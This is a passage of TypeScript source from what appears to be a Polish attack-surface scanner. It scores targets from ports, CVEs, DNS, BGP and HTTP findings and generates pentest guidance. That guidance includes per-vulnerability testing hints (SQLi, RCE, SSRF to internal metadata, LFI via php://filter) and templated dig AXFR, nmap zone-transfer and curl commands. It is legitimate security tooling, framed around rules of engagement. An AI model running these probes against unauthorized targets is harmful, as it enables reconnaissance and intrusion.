  add("DNSBL — wpisy z kodami", f.dnsblListedDetails?.length ? f.dnsblListedDetails.slice(0, 5).map(d => `${d.target} → ${d.name}${d.codes.length ? ` [${d.codes.join(",")}]` : ""}`).join(" · ") : undefined);
  add("DNSBL — zalecenia", f.dnsblAdvice?.length ? f.dnsblAdvice.slice(0, 3).join(" ") : undefined);
  const confirmedTakeover = (f.takeoverDetails || []).filter(d => d.state === "confirmed");
  add("Takeover", confirmedTakeover.length ? `🔴 potwierdzony: ${confirmedTakeover.map(d => d.host).join(", ")}` : f.takeoverDetails?.some(d => d.state === "dangling") ? `🟠 kandydaci: ${f.takeoverDetails.filter(d => d.state === "dangling").length}` : f.takeoverDetails?.length ? "✅ brak sygnałów" : undefined);
  add("Powierzchnia ataku", f.surfaceScore !== undefined ? `${f.surfaceScore}/100 · ocena ${f.surfaceGrade || surfaceGradeOf(f.surfaceScore).grade} (${surfaceGradeOf(f.surfaceScore).label})` : undefined);
  const techs = f.technologies || [];
  if (techs.length) {
    const groups = new Map<string, Tech[]>();
    for (const tech of techs) {
      const key = tech.name.toLowerCase();
      if (!groups.has(key)) groups.set(key, []);
      groups.get(key)!.push(tech);
    }
    const products = Array.from(groups.values());
    const withVersion = products.filter(group => group.some(tech => tech.version));
    const top = products.slice(0, 10).map(group => {
      const versions = uniq(group.map(tech => tech.version).filter(Boolean) as string[]);
      return `${group[0].name}${versions.length ? ` ${versions.join(" / ")}` : ""}`;
    });
    add("Technologie", `${products.length} produktów (${withVersion.length} z wersją): ${top.join(", ")}${products.length > top.length ? " …" : ""}`);
  }
  if (f.serverHeader || f.poweredBy) add("Banner HTTP", [f.serverHeader, f.poweredBy].filter(Boolean).join(" · "));
  add("Tytuł strony", f.httpTitle);
  add("Finalny URL", f.httpFinalUrl);
  add("Metody HTTP", f.httpMethods?.join(", "));
  add("CDN / reverse proxy", f.edgeProvider);
  add("WAF (sygnał)", f.waf);
  add("Nagłówki bezpieczeństwa", f.securityScore !== undefined ? `${f.securityScore}% · ocena ${securityGrade(f.securityScore).grade} (${(f.securityHeadersFound || []).length}/${f.securityHeaderCount || 0})${f.securityHeadersMissing?.length ? ` · brak: ${f.securityHeadersMissing.slice(0, 4).join(", ")}` : ""}` : undefined);
  add("Flagi cookies", f.cookieIssues?.length ? `⚠️ ${f.cookieIssues.slice(0, 4).join(" · ")}` : undefined);
  add("Sekrety w HTML", f.htmlSecrets?.length ? `⚠️ ${f.htmlSecrets.length} potencjalnych (${f.htmlSecrets.slice(0, 3).join(" · ")}${f.htmlSecrets.length > 3 ? " …" : ""})` : undefined);
  add("Mapy źródeł (source maps)", f.pageInfo?.sourceMaps?.length ? `${f.pageInfo.sourceMaps.length}: ${f.pageInfo.sourceMaps.slice(0, 3).join(", ")}` : undefined);
  add("SRI / treści mieszane", [f.sriIssues?.length ? `⚠️ SRI: ${f.sriIssues.length} hostów bez integrity` : "", f.mixedContent?.length ? `⚠️ mixed content: ${f.mixedContent.length}` : ""].filter(Boolean).join(" · ") || undefined);
  add("Formularze / cache", [f.pageInfo?.forms ? `${f.pageInfo.forms} formularzy${f.pageInfo.passwordForms ? ` (${f.pageInfo.passwordForms} z hasłem)` : ""}` : "", f.passwordFormCacheIssue ? "⚠️ hasła bez no-store/private" : ""].filter(Boolean).join(" · ") || undefined);
  add("Cache-Control", f.cacheControl);
  add("X-Robots-Tag", f.xRobotsTag);
  add("Raportowanie (CT/NEL)", f.reportingHeaders?.length ? f.reportingHeaders.join(" · ") : undefined);
  add("Kodowanie / kompresja", [f.charset && `charset ${f.charset}`, f.compression && `kompresja ${f.compression}`].filter(Boolean).join(" · ") || undefined);
  add("SRV", f.srvRecords?.length ? f.srvRecords.map(r => `${r.service}→${r.target}:${r.port}`).join(", ") : undefined);
  add("Standardowe pliki well-known", f.wellKnown?.length ? f.wellKnown.map(w => w.path).join(", ") : undefined);
  add("AXFR", f.zoneTransfer?.length ? `🔴 otwarty transfer strefy (${f.zoneTransfer.length} rekordów)` : undefined);
  add("Otwarte porty", (f.openPorts || []).length ? `${f.openPorts!.length}: ${f.openPorts!.join(", ")}` : undefined);
  add("Usługi portów", (f.portDetails || []).slice(0, 16).map(p => `${p.port} ${p.service}`).join(", ") || undefined);
  add("CVE", (f.cves || []).length ? `${f.cves!.length}: ${f.cves!.slice(0, 20).join(", ")}${f.cves!.length > 20 ? " …" : ""}` : undefined);
  add("🔥 CISA KEV", f.kevCves?.length ? `${f.kevCves.length}: ${f.kevCves.join(", ")}` : undefined);
  add("CVE z CPE", f.cpeCveCount ? `${f.cpeCveCount} (dopasowane do aplikacji)` : undefined);
  add("EOL / aktualność", f.eolStatus?.length ? `${f.eolStatus.filter(e => !e.supported).length} po EOL z ${f.eolStatus.length}: ${f.eolStatus.filter(e => !e.supported).map(e => `${e.name} ${e.version}`).join(", ") || "—"}` : undefined);
  add("WordPress — aktualność", f.wpChecks?.length ? `${f.wpChecks.filter(c => c.outdated).length} nieaktualnych z ${f.wpChecks.length}: ${f.wpChecks.filter(c => c.outdated).map(c => c.slug).join(", ") || "—"}` : undefined);
  add("CPE", (f.cpes || []).length ? `${f.cpes!.length}: ${f.cpes!.slice(0, 5).join(", ")}` : undefined);
  add("Domeny na IP", f.reverseIpCount);
  add("Pulsy OTX", f.otxPulses);
  add("OTX — tagi", f.otxTags?.length ? f.otxTags.slice(0, 20).join(", ") : undefined);
  add("OTX — HTTP (historia)", f.otxHttpCount ? `${f.otxHttpCount} portów z metadanymi HTTP${f.otxHttp?.length ? `: ${f.otxHttp.slice(0, 4).map(e => `:${e.port}${e.title ? ` „${e.title.slice(0, 40)}”` : ""}`).join(", ")}` : ""}` : undefined);
  add("OTX — popularność", f.otxPopularity);
  add("OTX — fałszywe trafienia", f.otxFalsePositive?.length ? f.otxFalsePositive.join(" · ") : undefined);
  add("OTX — typy IOC", f.otxTypeCounts && Object.keys(f.otxTypeCounts).length ? Object.entries(f.otxTypeCounts).sort((a, b) => b[1] - a[1]).slice(0, 10).map(([type, n]) => `${type}: ${n}`).join(" · ") : undefined);
  add("OTX — zakres pulsów", f.otxPulseRange);
  add("BGP — ścieżki (top)", f.bgpPaths?.length ? f.bgpPaths.slice(0, 3).map(p => `${p.path} (${p.rrcs} RRC)`).join(" · ") : undefined);
  add("BGP — upstreamy", f.bgpUpstreams?.length ? f.bgpUpstreams.slice(0, 12).join(", ") : undefined);
  add("BGP — ostatnie zmiany", f.bgpRecent ? `${f.bgpRecent.announce} A · ${f.bgpRecent.withdraw} W · ${f.bgpRecent.total} zdarzeń${f.bgpRecent.last ? ` · ostatnio ${f.bgpRecent.last}` : ""}${f.bgpRecent.flapping?.length ? ` · ⚠️ flapping: ${f.bgpRecent.flapping.length}` : ""}` : undefined);
  add("BGP — operatorzy originów", f.bgpOriginHolders?.length ? f.bgpOriginHolders.map(o => `${o.origin}${o.holder ? ` ${o.holder}` : ""}`).join(", ") : undefined);
  add("BGP — widoczność RIS", f.bgpVisibility ? `${f.bgpVisibility.notSeeing}/${f.bgpVisibility.fullTable} peerów nie widzi prefiksu (${f.bgpVisibility.probes} probe’ów)` : undefined);
  add("BGP — widoczność IPv6", f.bgpVisibility6 ? `${f.bgpVisibility6.notSeeing}/${f.bgpVisibility6.fullTable} peerów nie widzi prefiksu IPv6` : undefined);
  add("BGP — ostatnia obserwacja LG", f.bgpLgLatest);
  add("BGP — timeline originów", f.bgpTimeline?.length ? f.bgpTimeline.slice(0, 5).map(o => `${o.origin}: ${o.first?.slice(0, 10) || "?"}→${o.last?.slice(0, 10) || "?"} (${o.events})`).join(" · ") : undefined);
  add("BGP — źródła zmian", f.bgpRecent ? `${f.bgpRecent.peers ?? "—"} peerów · ${f.bgpRecent.prefixes ?? "—"} prefiksów${f.bgpRecent.communities?.length ? ` · społeczności BGP: ${f.bgpRecent.communities.slice(0, 5).join(", ")}` : ""}` : undefined);
  add("RPKI", f.rpkiStatus ? `${f.rpkiStatus}${f.rpkiRoas?.length ? ` · ROA: ${f.rpkiRoas.slice(0, 3).join(", ")}` : ""}` : undefined);
  add("Nagłówki — ujawnienia", f.infoDisclosure?.length ? f.infoDisclosure.slice(0, 6).join(" · ") : undefined);
  add("CORS", f.corsIssues?.length ? `⚠️ ${f.corsIssues.slice(0, 4).join(" · ")}` : f.corsEnabled ? "Nagłówki CORS obecne — sprawdź w Repeaterze, czy Origin nie jest odbijany zbyt szeroko" : undefined);
  add("OTX — malware / adwersarze", [f.otxMalware?.length ? `malware: ${f.otxMalware.slice(0, 10).join(", ")}` : "", f.otxAdversaries?.length ? `adwersarze: ${f.otxAdversaries.slice(0, 10).join(", ")}` : ""].filter(Boolean).join(" · ") || undefined);
  add("OTX — zakres danych", [
    f.otxPassiveCount ? `passive DNS: ${f.otxPassiveCount}` : "",
    f.otxUrlCount ? `URL: ${f.otxUrlCount}` : "",
    f.otxMalwareCount ? `malware: ${f.otxMalwareCount}` : "",
  ].filter(Boolean).join(" · ") || undefined);
  add("OTX — autorzy pulsów", f.otxAuthors?.length ? f.otxAuthors.slice(0, 10).join(", ") : undefined);
  add("OTX — kraje / branże", [
    f.otxCountries?.length ? `kraje: ${f.otxCountries.slice(0, 8).join(", ")}` : "",
    f.otxIndustries?.length ? `branże: ${f.otxIndustries.slice(0, 6).join(", ")}` : "",
  ].filter(Boolean).join(" · ") || undefined);
  add("OTX — ATT&CK / referencje", f.otxRelated?.length ? f.otxRelated.map(r => `${r.label}: ${r.count}${r.sample.length ? ` (${r.sample.slice(0, 4).join(", ")})` : ""}`).join(" · ") : undefined);
  add("BGP — okresy ogłaszania", f.bgpOriginTimeline?.length ? `${f.bgpOriginTimeline.length} okresów: ${f.bgpOriginTimeline.slice(0, 5).map(e => `${e.prefix}@${e.origin}`).join(", ")}` : undefined);
  add("BGP — originy w LG", f.bgpLgOrigins?.length ? f.bgpLgOrigins.join(", ") : undefined);
  add("PeeringDB IX / facility", f.peeringIx !== undefined || f.peeringFac !== undefined ? `${f.peeringIx ?? "—"} / ${f.peeringFac ?? "—"}` : undefined);
  add("Subdomeny", f.subdomainCount);
  add("Ryzyko subdomen", f.subdomainRisk ? `${f.subdomainRisk.score}/100 · ${f.subdomainRisk.label}` : undefined);
  add("Dostawcy NS (subdomeny)", f.nsProviderGroups?.length ? f.nsProviderGroups.slice(0, 8).map(g => `${g.provider} (${g.hosts.length})`).join(", ") : undefined);
  add("Rejestrator", f.domainRegistrar);
  add("Wiek domeny", f.domainAgeDays !== undefined ? `${f.domainAgeDays} dni` : undefined);
  add("Wygasa", f.domainExpiryDays !== undefined ? `${f.domainExpires} (za ${f.domainExpiryDays} dni)` : f.domainExpires);
  add("Dostawca DNS", f.dnsProvider);
  add("Nameservery", (f.nameservers || []).join(", "));
  add("Bezpieczeństwo poczty", f.emailSecurity);
  add("DNSSEC", f.dnssecOk === true ? "✅ potwierdzone przez resolver (AD)" : f.dnssecOk === false ? "brak potwierdzenia AD" : undefined);
  add("SPF — limit DNS", f.spfLookupCount !== undefined ? `${f.spfLookupCount}/10 zapytań (górne oszacowanie)` : undefined);
  add("MTA-STS / BIMI", [f.mtaStsFound ? "MTA-STS ✅" : "", f.bimiFound ? "BIMI ✅" : ""].filter(Boolean).join(" · ") || undefined);
  add("Dostawca e-mail", f.emailProviders?.length ? f.emailProviders.join(", ") : undefined);
  add("Usługi SaaS / weryfikacje", f.saasServices?.length ? f.saasServices.join(", ") : undefined);
  add("Zewnętrzne hosty (linki)", f.externalHosts?.length ? f.externalHosts.slice(0, 20).join(", ") : undefined);
  add("Certyfikaty CT", f.certCount);
  add("TLS wystawca", f.tlsLatest?.issuer);
  add("TLS ważny do", f.tlsLatest?.notAfter);
  add("Wayback URL-e", f.waybackUrls?.length);
  add("Źródła geo", f._geoSources);
  return rows.length ? { title: "🎯 Podsumowanie celu", rows } : null;
}
function computeSurfaceScore(f: Facts): void {
  let score = 0;
  const takeover = f.takeoverDetails || [];
  const confirmed = takeover.filter(d => d.state === "confirmed").length;
  const dangling = takeover.filter(d => d.state === "dangling").length;
  score += Math.min(40, confirmed * 20 + dangling * 8);
  if (f.zoneTransfer?.length) score += 14;
  score += Math.min(20, (f.kevCves?.length || 0) * 6);
  const criticalPorts = (f.portDetails || []).filter(p => portInfo(p.port).risk === "critical").length;
  const highPorts = (f.portDetails || []).filter(p => portInfo(p.port).risk === "high").length;
  score += Math.min(20, criticalPorts * 6 + highPorts * 2);
  if (f.securityScore !== undefined && f.securityScore < 75) score += Math.round((75 - f.securityScore) / 3);
  score += Math.round((f.dnsblScore || 0) / 5);
  if (f.openAdminPanels?.length) score += 8;
  score += Math.min(10, (f.corsIssues?.length || 0) * 4);
  score += Math.min(8, f.infoDisclosure?.length || 0);
  if ((f.certExpired || 0) > 0) score += 3;
  if (f.wildcardDns) score += 1;
  if ((f.bgpRecent?.total || 0) > 50) score += 2;
  score += Math.min(12, Math.round((f.subdomainRisk?.score || 0) / 4));
  if (f.sriIssues?.length) score += Math.min(6, 2 + f.sriIssues.length);
  if (f.mixedContent?.length) score += 5;
  if (f.passwordFormCacheIssue) score += 3;
  if (/^invalid/i.test(f.rpkiStatus || "")) score += 8;
  const riskyForm = (f.formFindings || []).filter(line => /GET|CSRF|action po HTTP|hasło w query/i.test(line));
  if (riskyForm.length) score += Math.min(5, riskyForm.length * 2);
  if (f.htmlSecrets?.length) score += Math.min(16, 6 + f.htmlSecrets.length * 2);
  const exposureWeight: Record<Exposure["severity"], number> = { critical: 16, high: 9, medium: 4, low: 1 };
  if (f.exposures?.length) score += Math.min(32, f.exposures.reduce((n, e) => n + exposureWeight[e.severity], 0));
  if (f.pageInfo?.jsFiles?.length) score += Math.min(4, f.pageInfo.jsFiles.length);
  if (f.pageInfo?.subpages?.length) score += Math.min(3, f.pageInfo.subpages.length);
  if (f.pageInfo?.params?.length) score += Math.min(4, Math.floor(f.pageInfo.params.length / 10));
  const pageRisks = f.pageFindings || [];
  if (pageRisks.some(p => /polem hasła|pola hasła|hasło/i.test(p) && /zewnętrzn/i.test(p))) score += 8;
  else if (pageRisks.some(p => /<base href>/i.test(p))) score += 4;
  score += Math.min(6, pageRisks.filter(p => /iframe|target="_blank"|autocomplete/i.test(p)).length * 2);
  score += Math.min(12, (f.eolStatus || []).filter(e => !e.supported).length * 5);
  score += Math.min(10, (f.wpChecks || []).filter(c => c.outdated).length * 4);
  if (f.pageInfo?.sourceMaps?.length) score += Math.min(4, f.pageInfo.sourceMaps.length);
  if ((f.otxMalwareCount || 0) > 0 || (f.otxUrlCount || 0) > 0) score += Math.min(8, Math.ceil(((f.otxMalwareCount || 0) + (f.otxUrlCount || 0)) / 5));
  const originSet = new Set((f.bgpOriginTimeline || []).map(e => e.origin));
  if (originSet.size > 1 || (f.bgpOriginTimeline || []).length > 1) score += Math.min(8, Math.max(2, originSet.size));
  const lgSet = uniq([...(f.bgpLgOrigins || []), ...(f.bgpOrigins || [])].filter(Boolean));
  if (lgSet.length > 1) score += 4;
  if (f.dnsblListedDetails?.length) score += Math.min(8, f.dnsblListedDetails.length * 2);
  score = Math.max(0, Math.min(100, Math.round(score)));
  f.surfaceScore = score;
  f.surfaceGrade = surfaceGradeOf(score).grade;
}

/** Sygnatura poprzedniego skanu tego samego celu (localStorage) — do sekcji "zmiany od poprzedniego skanu". */
type ScanSig = { ts: string; score?: number; ports: string[]; cves: string[]; kev: string[]; takeoverHosts: string[]; adminPanels: string[]; eol: string[]; wpStale: string[] };
function scanSignature(f: Facts): ScanSig {
  return {
    ts: new Date().toISOString(), score: f.surfaceScore,
    ports: (f.openPorts || []).map(String).sort(),
    cves: uniq([...(f.cveDetails || []).map(c => c.id), ...(f.cves || [])]).sort(),
    kev: [...(f.kevCves || [])].sort(),
    takeoverHosts: uniq((f.takeoverDetails || []).filter(d => d.state === "dangling" || d.state === "confirmed").map(d => d.host)).sort(),
    adminPanels: [...(f.openAdminPanels || [])].sort(),
    eol: uniq((f.eolStatus || []).filter(e => !e.supported).map(e => `${e.name} ${e.version}`)).sort(),
    wpStale: uniq((f.wpChecks || []).filter(c => c.outdated).map(c => c.slug)).sort(),
  };
}
const SIG_PREFIX = "ipscanner:sig:v1:";
function loadScanSignature(key: string): ScanSig | null {
  try { const raw = localStorage.getItem(SIG_PREFIX + key); if (!raw) return null; const parsed = JSON.parse(raw) as ScanSig; return parsed && Array.isArray(parsed.ports) && Array.isArray(parsed.cves) ? parsed : null; } catch { return null; }
}
function saveScanSignature(key: string, sig: ScanSig): void {
  try { localStorage.setItem(SIG_PREFIX + key, JSON.stringify(sig)); } catch {}
}
function sigDelta(prev: ScanSig, cur: ScanSig): string {
  const diff = (a: string[], b: string[]) => ({ added: b.filter(x => !a.includes(x)), removed: a.filter(x => !b.includes(x)) });
  const lines: string[] = [];
  const pd = diff(prev.ports, cur.ports); if (pd.added.length) lines.push(`Nowe otwarte porty: ${pd.added.join(", ")}`); if (pd.removed.length) lines.push(`Zamknięte porty: ${pd.removed.join(", ")}`);
  const cd = diff(prev.cves, cur.cves); if (cd.added.length) lines.push(`Nowe CVE: ${cd.added.slice(0, 12).join(", ")}${cd.added.length > 12 ? ` … (+${cd.added.length - 12})` : ""}`); if (cd.removed.length) lines.push(`CVE już nie raportowane: ${cd.removed.slice(0, 8).join(", ")}${cd.removed.length > 8 ? " …" : ""}`);
  const kd = diff(prev.kev, cur.kev); if (kd.added.length) lines.push(`🆕 Nowe KEV: ${kd.added.join(", ")}`);
  const td = diff(prev.takeoverHosts, cur.takeoverHosts); if (td.added.length) lines.push(`Nowe dangling/takeover: ${td.added.slice(0, 10).join(", ")}`); if (td.removed.length) lines.push(`Takeover wyjaśnione: ${td.removed.slice(0, 10).join(", ")}`);
  const ad = diff(prev.adminPanels, cur.adminPanels); if (ad.added.length) lines.push(`Nowe panele admin: ${ad.added.slice(0, 8).join(", ")}`);
  const ed = diff(prev.eol, cur.eol); if (ed.added.length) lines.push(`Nowe wersje po EOL: ${ed.added.slice(0, 8).join(", ")}`);
  const wd = diff(prev.wpStale, cur.wpStale); if (wd.added.length) lines.push(`Nowo nieaktualne komponenty WP: ${wd.added.slice(0, 8).join(", ")}`);
  const scoreLine = `Poprzedni skan: ${(prev.ts || "").slice(0, 19).replace("T", " ")} UTC · ocena powierzchni ${prev.score ?? "?"} → ${cur.score ?? "?"}${prev.score !== undefined && cur.score !== undefined ? ` (${cur.score >= prev.score ? "+" : ""}${cur.score - prev.score})` : ""}`;
  return lines.length ? `${scoreLine}\n${lines.join("\n")}` : `${scoreLine}\nBrak istotnych zmian: porty, CVE/KEV, takeover, panele, EOL i WP bez zmian.`;
}
/** Wiek publikacji CVE w czytelnym formacie (np. "3,2 r." / "5 mies."). */
function cveAge(published?: string): string {
  if (!published) return "";
  const ts = new Date(published).getTime();
  if (!Number.isFinite(ts)) return "";
  const days = Math.max(0, Math.floor((Date.now() - ts) / 864e5));
  if (days >= 365) return `${(days / 365).toFixed(1).replace(".", ",")} r.`;
  if (days >= 30) return `${Math.floor(days / 30)} mies.`;
  return `${days} dni`;
}
/** Praktyczna podpowiedź „jak testować / czym potwierdzić” dopasowana do klasy podatności CVE (CWE + słowa kluczowe). */
function cveTestHint(c: CveMeta): string {
  const t = `${c.cwe || ""} ${c.title || ""} ${(c.description || "").slice(0, 600)}`.toLowerCase();
  if (/cwe-89|sql injection|sqli/.test(t)) return "SQLi — wstrzyknij payload z PoC w parametr w Burp Repeaterze, porównaj treści/czasy odpowiedzi (boolean/time-based); sqlmap tylko w RoE; dowód: różnica odpowiedzi lub błąd SQL.";
  if (/cwe-79|cross-site scripting|\bxss\b/.test(t)) return "XSS — Repeater: payload z PoC w parametr/nagłówek, sprawdź odbicie i kontekst w odpowiedzi; przy stored XSS druga przeglądarka/konto testowe; dowód: wykonany marker (alert/console).";
  if (/cwe-78|command injection|os command|remote code execution|\brce\b|code injection|code execution|deserial|insecure deserialization|cwe-502|cwe-94|cwe-77|jndi|log4shell/.test(t)) return "RCE/wykonanie kodu — najpierw check/nieinwazyjny test w labie; na celu jeden payload 1:1 w Burp Repeaterze (lub msf check), obserwuj odpowiedź i czasy; przy blind użyj Collaboratora; dowód: wynik polecenia/callback.";
  if (/cwe-918|server-side request forgery|\bssrf\b/.test(t)) return "SSRF — w parametrze URL/host/plik podstaw adres Burp Collaboratora; sprawdź, czy serwer wykonuje żądanie (DNS/HTTP callback) i czy da się sięgnąć do metadanych/usług wewnętrznych (tylko w RoE); dowód: callback Collaboratora.";
  if (/cwe-611|\bxxe\b|xml external/.test(t)) return "XXE — Repeater: podmień XML na payload z PoC z zewnętrznym DTD/encją; przy blind DTD na Collaboratorze; dowód: ujawniona treść pliku lub callback.";
  if (/cwe-22|cwe-23|path traversal|directory traversal|\blfi\b|local file inclusion|\brfi\b|file inclusion|arbitrary file read/.test(t)) return "Path traversal/LFI — Repeater: podmień parametr ścieżki na payload z PoC (../../, wrapper php://filter), porównaj treść odpowiedzi; dowód: odczytany plik/ścieżka.";
  if (/cwe-434|unrestricted upload|arbitrary file upload|file upload/.test(t)) return "Upload pliku — Repeater/Intruder: wyślij plik testowy z rozszerzeniem/typem z PoC, sprawdź, czy trafia do webroot i czy jest wykonywany; dowód: dostępny URL pliku lub wykonany marker.";
  if (/cwe-287|cwe-306|authentication bypass|improper authentication|missing authentication|login bypass/.test(t)) return "Auth bypass — Repeater: powtórz żądanie bez cookies/tokenu albo zmodyfikowanym tokenem jak w PoC; porównaj status i treść z żądaniem uwierzytelnionym; dowód: dostęp do zasobu chronionego.";
  if (/cwe-862|cwe-639|cwe-863|\bidor\b|\bbola\b|missing authorization|improper authorization|privilege escalation|insecure direct object/.test(t)) return "Autoryzacja/IDOR — BApp Autorize + Repeater: wymień ID/rolę na obiekt innego konta testowego (A→B), porównaj odpowiedzi; dowód: dane obiektu B zwrócone dla sesji A.";
  if (/cwe-352|\bcsrf\b|cross-site request forgery/.test(t)) return "CSRF — Burp: sprawdź, czy żądanie zmieniające stan przechodzi bez tokenu CSRF/Origin/Referer (Repeater + usunięcie nagłówka/parametru); dowód: zmiana stanu bez tokenu.";
  if (/cwe-601|open redirect|url redirection/.test(t)) return "Open redirect — Repeater: podstaw parametr url/next/return z PoC na obcy host i sprawdź nagłówek Location; dowód: 3xx na zewnętrzną domenę.";
  if (/cwe-400|denial of service|\bdos\b|resource exhaustion/.test(t)) return "DoS — NIE testuj na produkcji; weryfikuj wyłącznie w labie/na kopii i tylko w uzgodnionym zakresie; dowód: opis mechanizmu + potwierdzenie wersji.";
  if (/cwe-200|cwe-209|information disclosure|info disclosure|exposure of sensitive|sensitive information/.test(t)) return "Info disclosure — pasywnie: sprawdź odpowiedź/plik z PoC w HTTP history, bez wysyłania destrukcyjnych payloadów; dowód: zrzut ujawnionej treści (zredagowany).";
  if (/default credential|default password|hardcoded|weak password/.test(t)) return "Domyślne/stałe dane — sprawdź tylko na kontach testowych w RoE, bez brute-force; dowód: udane logowanie testowe (bez kopiowania danych).";
  return "Ogólna weryfikacja — potwierdź wersję (banner + plik/nagłówek), porównaj przedział podatnych wersji z PoC, wykonaj nieinwazyjny check (MSF check / szablon Nuclei), a potem pojedyncze żądanie 1:1 w Burp Repeaterze z zapisem odpowiedzi.";
}
/** Rozszerzony, czytelny opis CVE dla karty Priorytety (metryki + tytuł + opis + podatne zakresy). */
function cvePriorityLine(c: CveMeta): string {
  const bits: string[] = [c.id];
  if (c.kev) bits.push(`🔥 KEV${c.kevDue ? ` (łatka do ${c.kevDue.slice(0, 10)}${c.kevAdded ? `, dodano ${c.kevAdded.slice(0, 10)}` : ""}${c.kevRansomware ? `, ransomware: ${c.kevRansomware}` : ""})` : ""}`);
  if (c.cvss !== undefined) bits.push(`CVSS ${c.cvss}${c.severity ? ` ${c.severity}` : ""}${c.cvssVector ? ` [${c.cvssVector}]` : ""}`);
  if (c.epss !== undefined) bits.push(`EPSS ${(c.epss * 100).toFixed(2)}%${c.percentile !== undefined ? ` (p${(c.percentile * 100).toFixed(1)})` : ""}`);
  if (c.cwe) bits.push(String(c.cwe).slice(0, 60));
  if (c.published) bits.push(`${c.published.slice(0, 10)}${cveAge(c.published) ? ` (wiek ${cveAge(c.published)})` : ""}`);
  if (c.affected?.length) bits.push(`podatne: ${c.affected.slice(0, 2).join("; ")}`);
  const head = bits.join(" · ");
  const title = c.title ? `\n   Tytuł: ${c.title.slice(0, 200)}` : "";
  const desc = c.description && c.description !== c.title ? `\n   Opis: ${c.description.replace(/\s+/g, " ").slice(0, 360)}${c.description.length > 360 ? "…" : ""}` : "";
  return `${head}${title}${desc}\n   Jak testować: ${cveTestHint(c)}`;
}
/** Karta źródłowa sygnału priorytetu — przypis „Źródło danych” (śledczość wyniku). */
function prioritySource(label: string): string {
  if (/takeover|AXFR|subdomen/i.test(label)) return "DNS i subdomeny (DoH, CT-logi, test AXFR) — karty subdomen, takeover i DNS";
  if (/KEV|CVE|End-of-Life|WordPress|Wersje aplikacji/i.test(label)) return "NVD / CIRCL / CVE.org, endoflife.date, WordPress.org — karty CVE, CPE→NVD i technologii";
  if (/port|usług|panel|ekspozycj/i.test(label)) return "Shodan InternetDB (porty i bannery) — karty portów i Shodan";
  if (/CORS|cookie|metod|formularz|nagłów|sekret|source map|Mixed|mixed|SRI|frontendu|endpoint|hasła|base href/i.test(label)) return "analiza HTTP/HTML na żywo — karta nagłówków HTTP i aplikacji";
  if (/DNSBL|blacklist|Tor|StopForumSpam|OTX|zagroż|reputac/i.test(label)) return "reputacja i OSINT — karty DNSBL, AlienVault OTX, Tor i StopForumSpam";
  if (/BGP|RPKI|MOAS|prefiks|ASN|origin/i.test(label)) return "routing — karty RIPEstat/BGP i PeeringDB";
  if (/SPF|DMARC|DKIM|poczta|e-mail|certyfikat|domen|TLS|wildcard/i.test(label)) return "DNS, poczta i TLS — karty domeny, e-mail i certyfikatów";
  if (/sekret|token/i.test(label)) return "analiza HTML — karta nagłówków HTTP i aplikacji";
  return "dane pasywne skanera — szczegóły w kartach źródłowych";
}
/** HTML: blok „CVE → dopasowane aplikacje/wersje” z bezpośrednimi pobraniami PoC (wielokrotnego użytku w Priorytetach). */
function cveMatchedAppsBlockHtml(f: Facts, ids: string[], limit = 8): string {
  const parts: string[] = [];
  for (const id of uniq(ids.map(x => x.toUpperCase())).slice(0, limit)) {
    const html = cveMatchedAppsHtml(f, id);
    if (html) parts.push(`<b>${esc(id)}</b> — ${html}`);
  }
  return parts.join("<br>");
}
/** „Dla pentestera” — rozwinięcie każdego punktu Priorytetów: co to znaczy, kroki, narzędzia, Burp, dowód. */
function priorityPentestGuide(f: Facts, label: string, detail: string): string {
  const host = f.hostname || (f.ip && f.ip.includes(":") ? `[${f.ip}]` : f.ip || "[cel]");
  const base = f.baseDomain || f.hostname || "[domena]";
  let origin = `https://${host}`;
  try { if (f.httpFinalUrl) origin = new URL(f.httpFinalUrl).origin; } catch {}
  const t = `${label} ${detail}`.toLowerCase();
  let g: { meaning: string; steps: string; tools: string; burp: string; proof: string };
  if (/takeover|dangling|porzucone cname/.test(t)) {
    g = {
      meaning: "Rekord DNS wskazuje na zwolniony zasób usługi hostingowej — jeśli ktoś zarejestruje tę nazwę, przejmie ruch i treść pod zaufaną subdomeną (phishing, kradzież cookies domeny nadrzędnej, obejście allowlisty).",
      steps: "1) Potwierdź łańcuch CNAME i odpowiedź hosta (dig +short CNAME, curl -skL). 2) Sprawdź u dostawcy usługi, czy zasób jest wolny i jak wygląda weryfikacja własności. 3) Nie publikuj treści — zrób kontrolowany dowód (np. unikalny plik/token) tylko w RoE i po uzgodnieniu z właścicielem. 4) Opisz właścicielowi: usuń rekord CNAME/NS albo odzyskaj zasób.",
      tools: `dig +short CNAME ${host} · dig +short A ${host} · curl -skIL ${origin}/ · whois/nslookup dla CNAME`,
      burp: "Target → Scope dodaj host; Repeater z Host: [subdomena]; porównaj odpowiedź z produkcją (strona parkingu/błąd usługi = trop); zapisz nagłówki i ciało odpowiedzi.",
      proof: "zapisany CNAME + odpowiedź HTTP hosta z datą (zredagowana) + potwierdzenie u dostawcy, że zasób jest nieprzypisany.",
    };
  } else if (/axfr|transfer strefy/.test(t)) {
    g = {
      meaning: "Serwer DNS oddaje pełną strefę każdemu pytającemu — atakujący dostaje mapę hostów wewnętrznych, dev, SRV, TXT i potencjalne cele bez skanowania.",
      steps: `1) Zanotuj NS z karty DNS. 2) Powtórz dig AXFR @[NS] ${base} na każdym autorytatywnym NS. 3) Porównaj rekordy z CT/subdomenami i oznacz nowe hosty do testu (w RoE). 4) Zgłoś otwarty transfer jako wysokie ryzyko.`,
      tools: `dig @[NS] ${base} AXFR · dnsx -d ${base} -a -resp -silent · nmap -Pn -p 53 --script dns-zone-transfer --script-args dns-zone-transfer.domain=${base} ${host}`,
      burp: "Burp nie testuje AXFR — użyj go do weryfikacji hostów ujawnionych w strefie (Scope + Repeater na nowe nazwy).",
      proof: "zapisany wynik dig AXFR z listą rekordów (dowód otwartego transferu) lub zrzut odmowy po naprawie.",
    };
  } else if (/ujawnion|ekspozycj|wrażliw|\.git|\.env|backup|actuator|phpinfo/.test(t)) {
    g = {
      meaning: "Publicznie dostępny artefakt (kod, konfiguracja, backup, panel diagnostyczny) ujawnia sekrety, strukturę kodu lub dane dostępowe i często prowadzi do pełnego przejęcia aplikacji.",
      steps: `1) Potwierdź ścieżkę w Repeaterze/curl (status, nagłówki, krótki zredagowany fragment). 2) Sprawdź, czy dostęp działa bez logowania i czy plik nie jest SPA fallbackiem. 3) Poszukaj w artefakcie sekretów/endpointów (gitleaks na pobranym fragmencie) — nie pobieraj hurtowo baz. 4) Zgłoś natychmiast, zrotuj ujawnione sekrety, usuń artefakt z produkcji.`,
